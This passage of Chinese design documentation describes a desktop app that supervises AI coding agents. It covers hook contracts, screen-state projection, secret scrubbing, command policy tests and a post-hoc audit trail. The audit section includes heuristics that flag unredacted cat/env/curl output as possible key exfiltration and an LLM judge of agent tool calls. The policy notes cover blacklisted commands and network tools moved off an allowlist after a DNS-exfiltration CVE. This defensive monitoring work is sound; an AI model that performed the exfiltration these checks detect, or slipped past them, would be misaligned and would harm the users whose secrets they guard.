**Hook 契约 v2 与版本诊断（2026-11-23）**：原生 Hook 使用固定契约版本，CLI 版本只作诊断，不再决定能否启用；未登记的新版本同样可启用与修复，`known_good_versions` 不进入任何启用 / 修复 / 归约条件。v1 安装继续进入自动写限制集合（fail-closed），但**不接收** v2 事件，只能由用户显式修复迁移（复用原 installation id、删除旧 Kaya 自有条目、只写 v2 参数）或显式停用；旧 reader 读到 v2 安装清单时 fail-closed，回滚不复活旧协议。Kimi 的安装后配置校验只调用其官方只读入口 `doctor config`（固定参数、目标配置根、stdout / stderr 全部丢弃、1500ms 绝对上限，短于配置写锁 2 秒等待），失败只回滚本次事务；其他三家没有已确认入口时不执行任何校验命令，也不臆造命令。

安装证据扫描由 Collector 既有后台 worker 每 30 秒对活跃原绑定执行一次：只读取原 CLI 可执行文件 / 可验证脚本与已有安装清单的元数据，锁外 IO、整轮共享 128MiB 预算、哈希缓存短锁且最多 16 项；只有元数据变化才运行有界版本诊断。结果只存内存，不新增持久文件、不上传、不产生网络出口，`~/.kaya/agent-observation/` 的文件集合与权限不变。每绑定兼容性（Stable / Checking / Conflict）与十进制 epoch 仅存在于该 profile 的 Collector 内存；checking 只新增对自动操作的否决，不改变原 Gate、不创建任务、不解除已有暂停，也不记录屏幕正文。解除新增否决只接受当前 epoch 的真实白名单起点事件（`SessionStarted` / `PromptSubmitted` / `TurnStarted`）；没有起点的 Agent（OpenCode 以 `ActivityRunning` 表示运行）需用户显式「继续自动操作」补 `known_origin`，之后仍需新鲜事件才恢复。能力矩阵固定 11 类且 `turn_end` 独立；契约 / 协议、旧 epoch 与字段级拒绝使用相互独立的计数，事件正文、路径、命令与凭据都不进入计数、日志、IPC 或诊断导出。

**统一只读状态投影（2026-11-23，阶段 2）**：在原生 Hook 之上，Kaya 把屏幕帧、原生事件与写域身份融合成统一只读投影（`AgentStateProjection`），供本机 UI、`agent_state` 工具视图、coordination read model 与 peer 同步共用。完整投影只存内存，按 `pane + agent + generation + writer 注册身份` 逐字配对，不做晚绑定；它不是任务完成、写入授权或 Claim / Acceptance 证明，scheduler、能力许可、自动写检查与 `AutomaticWriteCheck` 均不消费它，read model 的 activity / task_health / capability 字段在投影附加前后逐字不变（Rust tripwire 锁定）。缺 Hook 绑定的屏幕实例经投影显示，不伪造原生来源。

投影出口一律窄化并只含枚举、计数与固定短码：activity / turn / pending（permission、input 两槽）/ background 的状态词表、≤128 计数、来源 / 置信度 / 健康枚举与观察时间戳；runtime 四字段（model / thinking / permission / context）的字符串值只出现在本机完整 IPC 投影并经 Strict scrub；`agent_state` 与 peer 窄出口结构性不含 runtime，无需也不得以 scrub 代替字段窄化；兼容性为 Stable / Checking / Conflict 枚举加十进制字符串 epoch 与白名单能力证据行；后台 `Partial` 计数不代表全部完成。原生 session / turn / request ID、writer 注册身份（peer 出口）、进程细节与屏幕正文不进入 `agent_state` 或 peer 载荷；peer 帧的可选 `state_projection(_schema=1)` 键缺省时旧端行为不变，发送侧按 `(generation, 值)` 去重，值不变不重发；接收侧在摘要静默 30 秒后按过期摘除，因此静止但仍在运行的实例摘要也会消失。该过期只停止展示，不推断对端失活、空闲或完成。远端投影随实例换代即失效，不跨代际复用。本阶段无新增持久文件、网络出口或 Tauri capability（`default.json` 仍恰好 5 条），旧 `NativeObservation`（schema=1）的载荷形状与语义保持不变。

**桌面观察订阅**以进程 epoch 和十进制水位向本机 UI 通知变化，标签栏和 Agent 侧栏读取同一个 Strict 清洗快照。快照包含本机 UI 已有的 PTY 会话引用、观察代号与只读事实，按精确会话匹配。源边沿、writer 注册身份、Collector 授权和采集代次仅保存在后端内存。断流和溢出先标记 gap，再从当前水位取快照。采集、源事件历史和过期检查在窗口隐藏或模型关闭时继续运行。原生监督通知只采用当前选定 session 中实际生效的事实，明确已终局回合的迟到请求留在历史边界，初始接收及安全 fence 仍独立处理。

**本机 Codex 只读跟进**由用户逐实例授权。网关只接已确认模型和协议端点，并按用户选择的 token、费率及费用上限逐次预留。若测不到实际用量，试次仍按已预留上界记账。模型只接收 Strict 脱敏后的所选任务摘要、枚举状态和同实例实时快照。报告的事实字段取自后端观察，模型建议可能包含推断。任务摘要、报告及其待交付队列只驻内存。主 Chat 消费报告时使用临时 Codex 线程，报告正文不进入本机会话、镜像、审计或诊断日志。持久文件 `~/.kaya/supervision.json`（原子写临时文件 `supervision.json.tmp` 与常驻文件锁 `supervision.json.lock` 均 0o600）只保存实例锚散列、范围与授权引用、owner、水位及恢复状态；该文件族（含 `supervision.json`、`supervision.lock`、`.lock`/`.tmp`/`.bak` 点后缀变体、点后缀嵌套及可匹配它们的 `supervision.json.*` / `supervis*` 通配形态）纳入 Rust / TS 控制面拒写、受限回合敏感拒读与诊断导出排除（`export_excludes`）。关闭跟进、换 Chat owner、退出 Coding、登出或实例换代会撤回当轮发布与出站许可。确定性停滞照常评估。独立 Watchdog 的旧策略字段与诊断回执保持可读，现行程序退役时取消旧 pending。回滚到仍支持独立诊断的旧版时，保留的旧开关按旧版本语义生效。隔离验收专用的 G2 逐次安全见证审计环（`g2_safety_audit` 与 `verify_g2_safety`）仅在 `--features isolated-test` 下编译并受隔离身份闸限制，默认生产构建零编译、零监听且不增 capability；审计窗口只输出闭集状态、布尔与计数，不序列化任何正文、marker、路径或真实 PID。

**读屏正则健康（2026-11-23，阶段 3 Task 5）**：每 tab / agent / 类别的读屏正则健康度（`unknown` / `healthy` / `suspected_drift` / `degraded`）只存内存，条目按「类别、连续零命中轮数、帧尺寸、固定原因短码、最近命中时刻」记录，**不含屏幕正文、pattern 原文、版本推断或原生 ID**；表有界（每 tab 固定 4 类、全局最多 1024 条），随 tab / agent / 实例代号换代清理。失配只表示正则可能漂移，**不能**据此宣称当前 CLI 版本不受支持，界面也只展示枚举、尺寸与固定原因。`pattern_miss_suspected` 诊断日志只含 `tab_id`、`agent_id`、`category`、`misses`、`rows`、`cols`、`reason_code` 七个固定字段；此前的屏幕尾部原文（`screen_tail`）已删除，同一竞态条件下日志不再携带任何画面内容。健康度不是执行许可，不改变任何 Gate、写域、Claim 或任务验收。**2026-11-26 审核修复**：读屏 `Idle` 只有「idle 正则命中 + 同帧输入区 `Empty`」才计入命中；正则命中但输入区未证明为空时不再记 `healthy`：输入区归属不确定按固定短码 `idle_input_unconfirmed`（光标不在输入锚点行，正是真实桌面光标形态尚未实测的风险）计入有界 Idle streak，而输入区有可见草稿时按固定短码 `idle_input_not_empty` 只保留固定原因与 `Unknown`、**不累计** Idle drift streak（只保留非正文计数/状态与固定短码，不含屏幕正文，`pattern_miss_suspected` 字段集合不变）；四家真实桌面光标行位仍是 `sample_count=0 / not_measured`，不得把合成 fixture 的光标位置当成真实形态。

**结构化屏幕证据与对照矩阵（2026-11-25，阶段 3 Task 1–6）**：读屏只在同一把网格锁、同一次 vt100 渲染的**当前活动帧**内取证据，按活动对话框 / 输入区 / 状态栏区域消费正文；不读 scrollback、不跨帧拼装、不用两次渲染拼接。`ScreenObservation` 只含 activity 词表、输入区状态、帧指纹、resize 代际与采样时刻，不含屏幕正文；`IdleCandidate` 额外要求同帧输入区为空证明、无 busy veto、无活动对话框，它**不等于** turn / task 完成，不生成 Acceptance、不释放 Claim，也不进入 `RuntimeIdleProof`。区域证据、pattern health 与统一投影都是纯内存只读事实：融合不能授权执行，读屏通道缺失 / 画面 Unknown 只让对应字段（activity、input、status、pattern health、runtime 屏幕事实）降级为未知，不改写授权、写域、Claim、任务验收或旧执行安全事实。未登记 CLI 版本只进入 Compatibility Checking / Conflict，不能禁用或改写屏幕证据。合成尺寸 / 时序矩阵（4 Agent × 24–200 列 × 短长屏 × 空闲 / 等待 / 静态工作，加 resize / 连续权限 / 排队输入 / 同 cwd 双实例）只用于确定性回归与 **post-refactor 回归快照的方向性对照**（a940df28 已含 Task 1–5；**原始改前基线没有用同一矩阵测过**，因此不是改造前 / before-after 证据，只作方向锁）；真实时间对齐语料与四 CLI 桌面矩阵仍为 `sample_count=0 / not_measured`，不得把合成数字当真实误报率。

---

## 9. 审计 Trail(事后取证)

源码: `src/lib/audit.ts` + `auditTypes.ts` + `auditEval.ts`

每次 chat session 开启时,前端 `recordEvent` 把事件落到
`~/.kaya/audit/s_<sessionId>/events-*.jsonl`(7 类定义,其中
`reasoning-chunk` 为 legacy,新会话实际落其余 6 类):

1. `session-start` — 会话开始(记 `previousSessionId`,链可追溯)
2. `user-input` — **scrub 后**的输入 + 原始字节数 + redactions
3. `tool-call-decided` — policy / safety 决策 + 阶段 + 理由
4. `tool-call-completed` — 执行结果 + redactions + error
5. `assistant-turn` — 完整一轮输出 + `systemPromptFingerprint` + `durationMs`
6. `reasoning-chunk` — 推理流式片段(**legacy**:round-114 起 reasoning 批量
   并入 `assistant-turn.reasoning` 字段,本事件仅为回放旧 JSONL 兼容保留)
7. `error` — 错误事件

`UserInputEvent.text` 是 scrub 后的文本,**不是**原始输入 — JSONL
文件本身不会泄漏 secret。

带图消息的 `user-input` 事件只附 `images: [{ mime, bytes }]` **元信息**
(类型与字节数),图片内容不落审计 JSONL(2026-10-02,粘贴图片);debug
capture 的 history 过滤只序列化 role + content,`Message.images` 永不进
debug dump(`debug_history_filter_never_serializes_images` 测试锁)。两层都
不含图片字节,「审计 / 导出无图」由此结构性成立。前端 32 MiB live 预算
淘汰(2026-11-12,§2 / §4.2.1)不改变本口径:淘汰只摘内存 dataURL 强
引用,审计与 debug 仍只有元信息、零图片字节。

通用 Agent 配置优化(§8.3,2026-10-21;2026-10-24 起共 6 类)的事件是
`config-optimize-proposed` / `config-optimize-granted` /
`config-optimize-applied` / `config-optimize-rolled-back` /
`config-optimize-apply-failed`(验证未通过**且**自动回滚也失败)/
`config-optimize-undone`(用户在应用成功后主动撤销,只在真恢复时写零值
事件;与「自动回滚」区分):由壳层
写入**同一个 session 的 audit JSONL**(不是只进 app_log),payload 只含
agent_id、proposal_id、条目数与**键名** —— 值绝不进审计。

模型网关(§7.11,2026-10-13)的命中审计是另一类事件(网关专属)
`gateway-scrub`:由网关进程自己写入(session 固定 `"gateway"`,
独立于任何 chat session),**只记类别计数 / 字节数 / 路径 / agent /
动作(tokenized / warned / unknown-path),绝不记请求体 / 真值 /
令牌还原值**——「零内容」是硬不变量,网关侧有测试锁死;前端
`auditTypes.ts` 有同形镜像类型。

### 9.1 三层评估

Menu → Safety audit → "Evaluate" 对保存的会话跑三遍:

**Pass 1 · 规则回放** — 用当前版本的 policy + safety + scrub 规则,
对 recorded `tool-call-decided` 事件重跑。**任何决策 / 阶段 / 理由
的漂移**都会标记 — 规则升级后,过去哪些决策在今天会不一样,立刻可见。

**Pass 2 · 异常启发式**(4 条规则):
- `reader-without-redaction`:`cat` / `head` 等读取类跑了但 scrubber
  没命中(显式 trusted_read 阶段跳过)
- `network-without-redaction`:`curl` 输出 > 200B 但无 redaction
- `env-without-redaction`:`env` 输出含 `KEY=val` 但无 redaction
- `tool-call-without-reasoning-reflection`:thinking 模式开了,但 60s
  窗口内无 reasoning chunk(说明 LLM 发命令前没反思)

**Pass 3 · LLM-as-judge** — 唯一仍用 Vercel AI SDK v6 `streamText`
的代码路径(主 chat 走 Rust)。SDK的自定义fetch通过专用Tauri IPC把有界POST
Chat Completions交Rust代理感知输送,WebView不直接发judge网络请求;缓冲SSE后
仍由SDK解析text/reasoning。仅http(s)、禁redirect、总120s/建连15s、请求≤4MiB、
key≤16KiB、响应累计≤8MiB;取消会中止实际请求,非2xx不回显原始正文或敏感头。SDK失败也仅保留固定类别,禁默认console错误日志;
只有成功结果可显示judge正文/COT。
Judge 永远走 thinking mode —
审计是合规关键行为,不是用户偏好。Judge 自己的 COT 被捕获到
`JudgeResult.cot`,可在 UI 展开查看"评判的为什么"。

### 9.2 为什么需要三层

普通 LLM Agent 的失败模式是"闷声执行,事后才发现错了"。kaya
的设计哲学:你应当能**完整回放** AI 做的每一件事,包括**为什么**
做这件事。审计日志 + 三层评估 = 完整的"事后取证"能力,让"AI 是不是
把我的密钥传出去了"这种怀疑有可验证的答案。

---

## 10. Ollama 路径:推理与对话 / 工具内容零外发

Settings → Provider 选 **Ollama**,启动 `ollama serve`,完全本地推理:

- 推理与对话 / 工具内容不离开你的机器
- 登录后的使用情况心跳与经明确同意的云端 Token 用量上传是独立通道,不受 Provider 选择影响
- 无 API Key 需求
- 审计 / conversation / debug 仍按本机规则落盘
- 适用场景:隐私敏感工作、离线开发

---

## 11. 测试覆盖

### 11.1 Rust 端(`cargo test --lib`)

| 文件 | 测试数 | 锁的不变量 |
|---|---|---|
| `crates/kaya-core/src/llm/scrub.rs` | 181 | 30+ 类 secret 正则 + 整块 PEM 匹配 + 三档严格度映射;2026-08-20 review C3:JSON 形态 `"api_key": "…"` 值引号识别(`scrubs_api_key_json_quoted_value`);v3.0.7(2026-10-08):未闭合 PEM 兜底 / entropy `_`-`-` 扩字符 + UUID 守卫 / 8 条 gitleaks 对齐 pattern / AWS_KEY_RE 与 Bearer 对齐 / `scrub_env_value` / URL 凭据协议扩充;2026-10-08(同批):encoded-secret 解码重扫层 9 fixture(§7.9);2026-10-13(模型网关 T2/T3):网关规则表导出(`gateway_rules()` 42 条顺序 tripwire + `gateway_high_entropy_hit`)+ parity / 高熵语义测试;2026-11-25:URL 凭据密码段允许字面 `@`、多冒号与通用空用户名(两侧镜像)+ 两条规则以 Generic 进网关表;2026-11-26 复审:密码段边界只保留 userinfo 非法字符(合法 sub-delims / `^` `|` `` ` `` `<` `>` 留在段内、`?` `#` 不截断、`"` 阻断 JSON 跨字段)、裸 userinfo 分支恢复 base 覆盖、空密码不命中、TS 线性扫描器 + 固定种子差分 parity、网关 URL 重叠 fail-closed(嵌入标识符按既有单元扩展精确往返)与 wiremock 往返 |
| `crates/kaya-core/src/llm/policy.rs` | 319 | 3 语义表 + 永久 blacklist + allowlist-miss + 管道分段 + trusted read + trusted download(round-57)+ `..`/前缀相似 escape;2026-08-20 review C1/C2:flag 内联值(`--name=value` / `-eSCRIPT`)+ 管道位显式路径降级 + tr/cut/sort/uniq 误杀回归(2026-09-19 重测,见 §5.1);v3.0.7(2026-10-08):多行分段 / zsh `=(` 与 glob qualifier / brace 拒 / env 前缀危险名 / Select-String fail-closed / Windows 尾随字符 / 凭证目录硬拒上提 / IM 敏感子树拒读;2026-10-08(同批):`ping`/`traceroute`/`nslookup`/`dig`/`host` 移出 METADATA(CVE-2025-55284,§5.1) |
| `crates/kaya-core/src/llm/safety.rs` | 135 | DANGEROUS/REPL/OPERATION + heredoc/$(...)/`...` 递归(2026-10-06 R4 双语化重数:safety 128→135 / policy 257→266) |
| `crates/kaya-core/src/llm/user_input_guard.rs` | 12 | backend 跑同一 pipeline,防 devtools 直 invoke 绕过前端 guard(round-71 +6) |
| `crates/kaya-core/src/agents/config.rs` | 27 | 读-改-写保留未知键 + 按 agent 拒键表(执行 / 提权类)+ **模型身份拒键表 `denied_model_identity_keys`(四 agent,claude-code 另含 `env` 子表 16 键(含思考能力 / effort);2026-09-10)** + codex 的 `model_providers` 已由模型身份拒键整表拦下(`denied_patch_nested` 保留为扩展点,当前恒 `None`)+ 0o600 原子写与旧 0644 收紧(2026-08-20 review C3) |
| `crates/kaya-core/src/llm/agent.rs` + `agent_loop_tests.rs` | 25 + 73 = 98 | abort flag RAII + stream-idle watchdog + debug response guard + run_chat_loop scripted harness(round-117;2026-09-19 补任务队列 dispatch / verify 回合脚本化用例,spec `2026-09-19-agent-task-queue-design.md` 测试一节承诺项)+ debug modelProvider 全域映射锁(2026-09-04 重数,纠正 33 的历史漂移) |
| `crates/kaya-core/src/llm/openai_compatible.rs` | 91 | preset dispatch + thinking_params per provider(含 deepseek-chat 排除;2026-09-04 preset 扩容 Kimi/MiniMax/GLM/OpenCodeZen/Qwen/SiliconFlow 后重数) |
| `crates/kaya-core/src/llm/yunhou_chat.rs` | 93 | 内置 chat 消息转换 / 结构配对修复 / SSE 解析 / tool 聚合 / 错误映射 / mock 上游端到端(round-138)+ 旧版客户端人为裁剪已解除,`MAX_BUILTIN_TOOLS`(=16) 仅为历史常量保留、不再参与桌面裁剪或错误文案,`yunhou_chat_does_not_trim_messages_system_bytes_or_tools` 断言 30 条消息 / 40 KiB system / 24 个工具完整出站 |
| `src-tauri/src/llm_commands.rs::tests` | 73 | wire format 锁:snake_case OK / camelCase MUST fail(防 "undefined" 误诊)+ `chat_args_accepts_builtin_chat_flag`(round-138)+ schedules 字段 wire(2026-09-19 重数,纠正 13 的历史漂移)+ **桌面基础态工具集**(2026-10-22:基础态恒 15 个 / 不可裁工具数 ≤ 内置代理上限 / 基础态漂移检测 missing·unexpected / 环境性缺失豁免 / **漂移 warn 按形态去重** —— 同一形态只报一次,形态变化再报新的)+ 旧版工具裁剪已从生产路径移除,`remember_tools_trimmed` 仅为历史去重单测保留的 cfg(test) 辅助、不再产生 `llm_chat.tools_trimmed` |
| `crates/kaya-core/src/gateway/` + `crates/kaya-core/tests/gateway_proxy.rs` | 1050 + 19 = 1069 | 模型网关 Phase 1(2026-10-13,§7.11):内容寻址令牌确定性(同一 secret 两次请求令牌逐字节相同)/ 形状保持 + 单行 alphabet / vault 内存态(4096 条 FIFO) / SSE 跨 chunk 还原 / 三协议直通 + 逐跳头剥离 / 占位符与别名绝不出网关(注入后硬断言)/ 未知路径 D8+E1 / 审计零内容不变量 + 写盘失败跨 sink warn;wiremock 集成 19 条(全链路令牌化往返 / Strict 档 alias 存活 / 502 结构化 / without_url / URL 凭据上行令牌 + 回程逐字还原);2026-10-18 PR#107:迟到二次 401 / 刷新失败只按 expected bearer CAS 清理或替换,不覆盖较新凭据;2026-11-25:URL 凭据(含密码字面 `@`)Minimal / Balanced / Strict 三档令牌化、幂等且 `TokenRestorer` 可还原;2026-11-26:含 `?` / `#` / DB `[` `]` / 合法 sub-delims / `^` `|` `` ` `` `<` `>` 的密码与 username 整段令牌化、裸 userinfo 恢复覆盖、空密码不命中、跨恢复边界的占位符部分重叠 fail-closed(嵌入标识符按既有单元扩展精确往返)、wiremock 端到端往返;2026-11-27:补全回环 tokenless / `strict_unknown` 优先级、`gateway-scrub` 审计双端与通用 Responses→Chat 适配回归 |
| `src-tauri/src/gateway_tauri.rs::tests` | 125 | 网关壳层(2026-10-13):启停互斥串行化 / owner 互斥(blocked fail-closed)/ 端口顺延持久化 / 快照推送与 boot 对账 / wire 形状(snake_case 双包装);2026-10-15 发版重数 17→24;2026-10-18 Phase 3 与 PR#107 竞态回归后 37;2026-10-24 PR#131 复审补迁移版本戳故障注入用例,隐私统计清空计数修复后重数 53;2026-10-25 rebase 后按当前工作树重数 61 |
| `src-tauri/src/model_discovery.rs` | — | 用户显式在线查找只返回候选：`{data:[…]}`，上限 500 个 ID、2 MiB、10 秒，继承应用代理、禁 redirect。ID 经 trim、字符校验与去重；固定密钥前缀、Bearer、webhook、bot token 与不透明凭据形态只跳过并记计数。未登录/过期、无凭据的远程地址和 ChatGPT 静态目录均不探测。返回前复验同一编辑版本及实际凭据摘要，不写库、备份、绑定或路由。 |
| `crates/kaya-core/src/oauth/`（递归全部模块） | 93 | 供应商 OAuth(2026-10-17,Phase 3):RFC 8628 begin / poll 状态机(authorization_pending / slow_down / denied / expired / 5xx 重试)/ interval 夹取 1–30s + 15min deadline / 响应体 64 KiB 有界 / Kimi 官方常量与**四个** `X-Msh-*` 头(不发 hostname / 型号 / OS 指纹)/ 验证 URL host allowlist / refresh token 轮换与重试 / 401 重试 client / `invalid_grant` 类永久失效与 401·403 分流 / poll 401·403 与 `invalid_client` 终态 / `expires_in` 夹取 30 天 / 凭据端点 https 闸;错误全固定哨兵、device_code / token 不进 Debug / 日志 |
| `src-tauri/src/provider_auth.rs` | 29 | `resolve_bearer` 生命周期(2026-10-17):<300s 临期刷新 / per-provider refresh 单飞(锁内重读,刷新结果替换则直接返回)/ `ForceAfter401` 强制刷新 / refresh 401·403 → 纯内存 expired 标记 / 瞬态失败回旧 token(Automatic)或 `oauth_refresh_failed`(ForceAfter401)/ logout 撤销与在途 refresh 的锁序;二次 401 仅在 rejected bearer 仍为 current 时标 expired;token 只进出 keychain / 内存 |
| `src-tauri/src/provider_oauth.rs` | 30 | OAuth 命令与 flow 生命周期(2026-10-17):start 校验链(provider → auth_kind → preset → 目录可启动,coming / 无 oauth 一律 fail-closed)/ 六态 status 派生(pending / denied / expired / error 终态粘滞;无 entry 时 bundle 存在性 + expired 标记)/ cancel 幂等 / logout 仅本地清凭据 + 库 List 同步 / generation 核对与 `flows.complete` 原子提交线性化点(迟到 flow 写回 fail-closed)/ post_commit 仅成功提交触发 / wire DTO 无 device_code 与 token |
| `src-tauri/src/provider_chat.rs` | 21 | 统一 Chat resolver(2026-10-17,Phase 3 Task 5):`provider_id = None` 旧路径逐字不变 / 库解析 endpoint + 模型可用性(未启用 / 未声明协议族 fail-closed)/ OAuth bearer 注入 + 401 强制刷新重试一次 / api_key 与 oauth 凭据分流(API Key 401 不重放)/ 迟到二次 401 不遮蔽较新凭据;wire 的 api_key / base_url 被忽略 |

计数口径按源码逐文件匹配行首的 `#[test]` 与 `#[tokio::test(...)]` 属性，覆盖平台条件分支。网关递归含适配器和私有 TLS 测试。当前 scrub 181、网关核心 1050、网关集成 19、网关 Tauri 壳层 125。运行平台的通过数以 `npm run test:rust:workspace` 实跑结果为准。

**2026-10-30 应用内代理轮的 Shell 隔离不变量测试**:进程 env 前后逐键不变
（`net::proxy::tests::installing_proxy_never_touches_process_env` /
`proxy_tauri::tests::saving_proxy_config_never_touches_process_env`);应用代理
开启时子进程仍看到用户自己 export 的 proxy 值
（`run_shell::tests::run_subprocess_keeps_user_proxy_env_while_app_proxy_is_enabled`）;
两条 source tripwire 锁死泄漏形态 `std::env::set_var` / `CommandBuilder` /
`set_inherited_env` / `shell_profile`
（`net::proxy::tests::proxy_modules_never_write_shell_env` /
`proxy_tauri::tests::proxy_command_layer_never_writes_shell_env`）。代理层
测试计数（2026-11-02 静态实测）:`net/proxy.rs` 37 / `net/proxy_reqwest.rs` 24 /
`net/proxy_ws.rs` 35 / `net/proxy_app_exits_tests.rs` 17 /
`src-tauri/src/proxy_tauri.rs` 57。

> 数字是对上述模块的静态实测,不是估算。改 privacy 相关代码后必须再数一遍
> 并更新本节;不要用一次可能受已知 PTY 并行 flake 影响的 workspace 总数
> 替代模块计数。


### 11.2 TS 端(`npm test`)

- `src/lib/__tests__/scrubber.test.ts` — TS mirror 测试,锁 PEM 整块、
  多 key 独立、public key 不被误判
- `src/lib/__tests__/runShellPolicy.test.ts` — policy TS mirror
- `src/lib/__tests__/safety.test.ts` — safety TS mirror
- `src/lib/__tests__/userInputGuard.test.ts` — `originalBytes` 反映原始
  输入、整块 PEM、emoji 不被切
- `src/lib/__tests__/audit.test.ts` / `auditEval.test.ts` — JSONL recorder
  + 3-pass evaluator
- `scripts/native-headless-renderer.test.mjs`(Node 自带 test runner;`npm test`
  的 `test:scripts` 一段,CI 的 `test-ts` 腿 `npm ci` 后**真正执行**渲染器,
  无 `node_modules` 的裸 Rust 腿**显式跳过**)— 锁
  `src-tauri/src/agent_runtime/native_headless.mjs` 的渲染契约:stdout 是
  `{text, styles}`;正文**逐屏幕行**(行号 == 屏幕行号,尾部空行裁掉);
  `styles` 是**逐格**区间(屏幕行号 + 终端格列区间 + 背景索引);**默认背景
  不产生区间**(焦点证据只认显式背景,默认背景也进区间会让焦点行不唯一);
  宽字符占**两格**;非法输入**非零退出**(harness 把它当渲染失败,不静默
  接受空帧)。渲染只做**纯内存**变换:不读文件、不发网络、不落盘,输出只回
  调用方。**分工**:JS 侧锁的是渲染器的**原始逐格输出**;把逐格合并成
  「连续同背景区间」的那一层在 **Python 侧**(`native_harness.py` 的
  `_coalesce_styles`),由 `test_native_harness.py` 的**纯 Python**用例锁
  (不依赖 node / `@xterm/headless`,因此**没有 node_modules 的 Rust CI
  腿**也照跑不误 —— 焦点证据的关键桥接层在 CI 上不再是盲区)。
- `tests/e2e/model-provider-discovery.spec.ts`（Playwright mock）验证打开、登录与保存不自动查找、手点查找只返回候选、失败不改模型、选择后只改草稿，显式保存才更新库镜像；真实凭据与供应商契约不由 mock 证明。
- `tests/e2e/model-oauth.spec.ts`(Playwright,mock shim)— 供应商 OAuth
  前端链路:登录 pending(user_code / 复制 / 打开验证页 / 取消)→
  authorized → Chat wire(`provider_id` 存在且 api_key / base_url 不上
  wire)→ 退出登录回 idle 且库条目保留;expired / denied / error 三态
  + 重新登录入口;**OAuth 未开放形态**:出货目录(仅 API Key)下 UI
  不渲染 OAuth 入口,合成 coming fixture 覆盖选项置灰分支,均零
  `provider_oauth_start`;前端请求参数与 localStorage 无 token 字样。
  **边界**:mock 只证明前端编排与 wire 形状,不冒充 Kimi 真机协议兼容性
  / token 生命周期(Rust 侧由 cargo 测试锁);endpoint / key 选择由
  `src-tauri/src/provider_chat.rs` 的 cargo 测试锁定,e2e 不再断言明文
  wire

### 11.3 TS mirror ↔ Rust 同步(关键!)

`src/lib/{safety,runShellPolicy,scrubber}.ts` 是 Rust 端的 **deterministic
replay mirror**,**不是** live gate(实际 live gate 在 Rust 端)。存在的
理由:audit judge Pass 1 重放 recorded `tool-call-decided` 事件时用
TS mirror。**任何 Rust 端规则的修改必须同步改 TS mirror,否则 audit
judge 永远报 decision-drift**(已锁测试,见 `auditEval.test.ts`)。改时:

1. 先改 Rust 端(单测过)
2. 同步改 TS mirror
3. TS mirror 测过
4. 跑 auditEval 测过(Pass 1 漂移 0)
5. 更新 PRIVACY.md / README.md 涉及的部分

### 11.4 已知的高频漂移点

- `aws-access-key` / `github-pat-*` 这类 token 正则的字符类(`[A-Za-z0-9]`
  vs `[A-Za-z0-9_]` 漂移过两次,各锁了一个 round 的回归测试)
- PEM 类型变体(round-5 加 `ENCRYPTED`,round-7 加 `private key PRIVATE KEY`,
  每次都新加 BEGIN/END alternation pair)
- 命名映射(前端的 `strict` ≠ Rust 的 `Strict`,故意反着)
- placeholder 格式(round-19 统一到 `[REDACTED:<category>]`,前是
  Rust `[<category>]` / TS `[REDACTED:<category>]` 双格式)

---

原生运行时配置的真机测试只允许临时 HOME/XDG/CLI 数据根、白名单人工配置、fake key 与本次回环 mock。**证据平台分开记**:下面所有隔离真机证据都取自 **macOS**(`sandbox-exec` 隔离);**Windows 未做真机验收** —— 不得由 macOS 结果外推 Windows 真机支持(Windows 的 PTY / 渲染 / 焦点形态未采集,相关字段在 Windows 上按未验证对待)。测试入口先验证 OS 文件/网络/Mach 隔离，失败则连 CLI `--version` 也不启动；不读取真实 Keychain 或用户配置，不用真实账号绕过启动门槛，子进程由 finally kill+wait 回收。隔离 profile 只按名放行两个 Mach 服务：`com.apple.FSEvents`（Node 的 `fs.watch` 走 libuv 的 FSEvents，全封 mach-lookup 会让 CLI 启动即崩 `EMFILE: too many open files, watch`）与 `com.apple.system.opendirectoryd.libinfo`（只提供用户 / 组记录查询；实测 codex-cli 0.166.0 少了它 TUI 起不来，报 `config/read failed while checking remote project trust`）。钥匙串路径仍全封（探针实测 `com.apple.securityd` 查不到、拿不到端口），网络与文件隔离规则未放宽。Kimi Permission 已在隔离环境 Kimi Code 2.5.0 上取得三实例证据：A 改、**与 A 并发运行**的 B 不变、全新默认 HOME 的 C 仍是默认；配置侧以 A/B 稳定后的 HOME 清单为基线，操作后的差异只允许落在日志·缓存白名单内，且临时 HOME 里没有任何权限 / 思考档位的默认值写入（`config.toml` 逐字未变）。据此后端执行表、适配器与前端控件一致开放；当前状态是 Plan 时仍字段级 unsupported、零按键（不擅自退出 Plan）。Kimi 思考档位的核验用重开 `/effort` picker 读当前档位 —— 2.5.0 的 footer 只在模型声明了思考能力时渲染 `thinking:` 段，不能当权威来源。Codex 模型已在隔离环境 codex-cli 0.166.0 上取得三实例证据：走当前会话直参 `/model <已校验的 kaya/<slug> 别名>`（不发裸 model id / 显示名），提交后以**新鲜 `/status`** 的模型值核验（必须逐字等于目录里的完整行锚点 `provider 名 (模型 id)`）；不足时重开 `/model` picker 核验 —— 实测行形态 `› 2. <锚点> (current)  <锚点> (via Kaya)`：**完整行锚点确实在行里**（显示名 + 描述各一次），当前标记 `(current)` 在同一行，区域只认**最后一次**标题渲染（屏上留着旧 picker 渲染时不认旧的），且目标行必须**没在**打开 picker 之前那一屏里出现过（新鲜性闸）。命令回显与历史 transcript 都不算证据；session-only 由 A 改、**与 A 并发运行**的 B 不变、全新默认 HOME 的 C 仍是默认、配置清单**零差异**且无任何默认模型写入共同证明，并且 codex 自己写出 `for this session only` 转写。Codex 思考强度同样在隔离环境 codex-cli 0.166.0 上取得三实例证据：走当前会话直参 `/model --reasoning=<档位>`（**只改 reasoning effort、不改模型**），提交后以**新鲜 `/status`** 里 `Model:` 行尾部的 `(reasoning <档位>, …)` 后缀核验（状态栏不是权威来源 —— catalog 的 codex `status_patterns` 只解析 model）；该版本 `/status` 不展示时才重开 `/model` picker 读当前档位标记（实测 0.166.0 的 picker 只渲染模型行 → 兜底路径拿不到证据，fail-closed）。目标档位受两道闸约束：数据层声明的 Codex 闭集（闭集外 → 零写入的字段级 unsupported）与**当前模型的目录能力**（codex 自己拒不支持的档位并列出可用档位 → 字段级 unsupported，**绝不替换成别的档位**）。session-only 同样由 A 改、**与 A 并发运行**的 B 不变、全新默认 HOME 的 C 仍是默认、配置清单**零差异**且无任何默认模型或默认档位写入共同证明。隔离环境里 codex 以 `--no-daemon` 启动（官方自带的绕行方式：默认的 pid 托管 app server 需要 `ps`，而沙箱禁掉 `process-info*`；`--no-daemon` 不改变当前会话的模型控制面）。Codex Permission 在 2026-11-09 的隔离环境 codex-cli 0.167.0 上取得三实例证据：`auto` 只发送 `/permissions :workspace --reviewer=user`，`read only` 只发送 `/permissions :read-only`，两条均为编译期闭集直参，不开放任意 profile、policy、reviewer 